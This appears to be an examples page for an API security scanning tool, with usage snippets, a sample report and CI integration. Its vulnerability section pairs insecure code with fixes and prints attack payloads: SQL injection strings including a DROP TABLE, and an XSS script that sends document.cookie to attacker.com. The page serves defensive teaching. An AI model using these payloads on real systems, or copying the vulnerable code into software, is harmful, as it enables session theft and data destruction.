# API Security Analyzer - Examples

## 🌟 Usage Examples

### Example 1: Analyze Public API

```javascript
// Frontend - Analyzing JSONPlaceholder API

const input = {
  api_url: "https://jsonplaceholder.typicode.com/posts",
  deep_scan: false,
  include_attack_simulation: true
}

// Results will show:
// - Risk Score: ~30 (Low)
// - No critical vulnerabilities
// - Recommendations for security headers
```

### Example 2: Analyze with Swagger File

```javascript
const swaggerContent = `{
  "openapi": "3.0.0",
  "info": {
    "title": "Sample API",
    "version": "1.0"
  },
  "paths": {
    "/users": {
      "get": {
        "summary": "Get users"
      }
    },
    "/users/{id}": {
      "delete": {
        "summary": "Delete user"
      }
    }
  }
}`

const input = {
  swagger_file_content: swaggerContent,
  deep_scan: true,
  include_attack_simulation: true
}

// Analysis will:
// 1. Extract endpoints from Swagger
// 2. Check authentication requirements
// 3. Test endpoints with attack payloads
// 4. Generate vulnerability report
```

### Example 3: Getting AI Explanation

```javascript
// After analysis, click "Get AI Explanation" on any vulnerability

// System will generate:
// 1. Technical explanation of vulnerability
// 2. Real-world attack examples
// 3. Secure code fix in your language
// 4. Best practices to prevent similar issues
```

### Example 4: Chat with AI Assistant

```javascript
// Questions you can ask:

"What is SQL injection and how do I prevent it?"
→ AI will explain SQL injection with examples

"How do I secure API authentication?"
→ AI will provide authentication best practices

"What's the difference between CSRF and XSS?"
→ AI will explain differences with examples

"Generate a secure endpoint for user login"
→ AI will generate secure code example
```

## 🔍 Vulnerability Examples

### SQL Injection Vulnerability

**Vulnerable Code:**
```python
@app.get("/users/{user_id}")
async def get_user(user_id: str):
    query = f"SELECT * FROM users WHERE id = {user_id}"
    result = db.execute(query)
    return result
```

**Attack Payload:**
```
GET /users/1 OR 1=1
GET /users/'; DROP TABLE users; --
```

**Secure Code:**
```python
@app.get("/users/{user_id}")
async def get_user(user_id: int):  # Type validation
    query = "SELECT * FROM users WHERE id = ?"
    result = db.execute(query, (user_id,))  # Parameterized
    return result
```

### XSS Vulnerability

**Vulnerable Code:**
```javascript
<div v-html="userComment"></div>  <!-- Don't do this! -->
```

**Attack Payload:**
```html
<script>fetch('https://attacker.com/?cookie=' + document.cookie)</script>
<img src=x onerror="alert('XSS')">
```

**Secure Code:**
```javascript
<div>{{ userComment }}</div>  <!-- Safe - auto-escapes -->
// Or use DOMPurify for HTML content
```

### Missing Authentication

**Vulnerable Code:**
```python
@app.delete("/users/{user_id}")
async def delete_user(user_id: int):  # No auth check!
    db.delete("users", user_id)
    return {"status": "deleted"}
```

**Secure Code:**
```python
@app.delete("/users/{user_id}")
async def delete_user(user_id: int, current_user = Depends(get_current_user)):
    if current_user.is_admin:  # Auth & authorization
        db.delete("users", user_id)
        return {"status": "deleted"}
    else:
        raise HTTPException(status_code=403, detail="Forbidden")
```

## 📊 Report Example

### Sample Security Report

```json
{
  "title": "API Security Analysis Report",
  "generated_at": "2024-01-15T10:30:00Z",
  "api_url": "https://api.example.com",
  "summary": {
    "risk_score": 72.5,
    "risk_level": "High",
    "vulnerabilities_found": 4,
    "endpoints_analyzed": 12
  },
  "vulnerabilities": [
    {
      "type": "SQL Injection",
      "severity": "High",
      "score": 85.0,
      "endpoint": "/api/users/{id}",
      "owasp_category": "A03:2021 – Injection",
      "remediation": "Use parameterized queries..."
    },
    {
      "type": "Missing Security Headers",
      "severity": "Medium",
      "score": 65.0,
      "endpoint": "Global",
      "owasp_category": "A05:2021 – Security Misconfiguration",
      "remediation": "Add Content-Security-Policy header..."
    }
  ],
  "recommendations": [
    "URGENT: Address 1 critical vulnerabilities immediately",
    "Priority: Fix 2 high-severity issues within 48 hours",
    "Implement proper input validation on all endpoints",
    "Add security headers to all responses",
    "Enable WAF (Web Application Firewall)"
  ]
}
```

## 🧪 Test Scenarios

### Scenario 1: E-Commerce API

```
API Endpoints:
- GET /products
- GET /products/{id}
- POST /orders (protected)
- GET /orders/{id} (protected)
- DELETE /users/{id} (admin only)

Vulnerabilities Found:
✓ SQL Injection in /products/{id}
✓ Missing JWT validation in /orders
✓ Broken object level authorization
✓ No rate limiting on API

Risk Score: 82/100 (High)
```

### Scenario 2: Public Data API

```
API Endpoints:
- GET /data/weather
- GET /data/news
- POST /feedback

Vulnerabilities Found:
✓ XSS in feedback endpoint
✓ Missing security headers

Risk Score: 35/100 (Low)
```

## 🚀 Integration Examples

### Integrate with CI/CD Pipeline

```yaml
# GitHub Actions Example
name: Security Scan
on: [push, pull_request]

jobs:
  security-scan:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v2
      - name: Run API Security Analyzer
        run: |
          python backend/main.py &
          curl -X POST http://localhost:8000/analyze \
            -H "Content-Type: application/json" \
            -d '{"api_url":"http://localhost:3000"}'
```

### Python Client Example

```python
import requests
import json

# Configure analyzer
ANALYZER_URL = "http://localhost:8000"
API_TO_SCAN = "https://api.example.com"

# Start analysis
response = requests.post(
    f"{ANALYZER_URL}/analyze",
    json={
        "api_url": API_TO_SCAN,
        "deep_scan": True,
        "include_attack_simulation": True
    }
)

result = response.json()

# Process results
print(f"Risk Score: {result['total_risk_score']}")
print(f"Risk Level: {result['risk_level']}")

for vuln in result['vulnerabilities']:
    print(f"\n{vuln['type']} ({vuln['severity']})")
    print(f"  Score: {vuln['score']}")
    print(f"  Endpoint: {vuln['affected_endpoint']}")
    print(f"  Fix: {vuln['remediation']}")

# Export report
report_response = requests.post(
    f"{ANALYZER_URL}/generate-report",
    json=result
)

with open("security_report.json", "w") as f:
    json.dump(report_response.json(), f, indent=2)
```

## 💡 Tips & Tricks

1. **Regular Scanning**: Scan APIs monthly or after major changes
2. **Compare Results**: Track improvements over time
3. **Share Reports**: Export JSON reports to share with teams
4. **Document Fixes**: Keep records of implemented recommendations
5. **Use AI Explanations**: Learn from AI-generated fix examples
6. **Test Staging**: Always test on staging before production

## 🎯 Next Steps

1. ✅ Set up the application
2. 🔍 Analyze your first API
3. 📊 Review vulnerability report
4. 💬 Use AI to understand issues
5. 🔧 Implement recommendations
6. ✅ Re-scan to verify fixes
7. 📈 Track security improvements

---

For more examples and use cases, check the main README.md file.
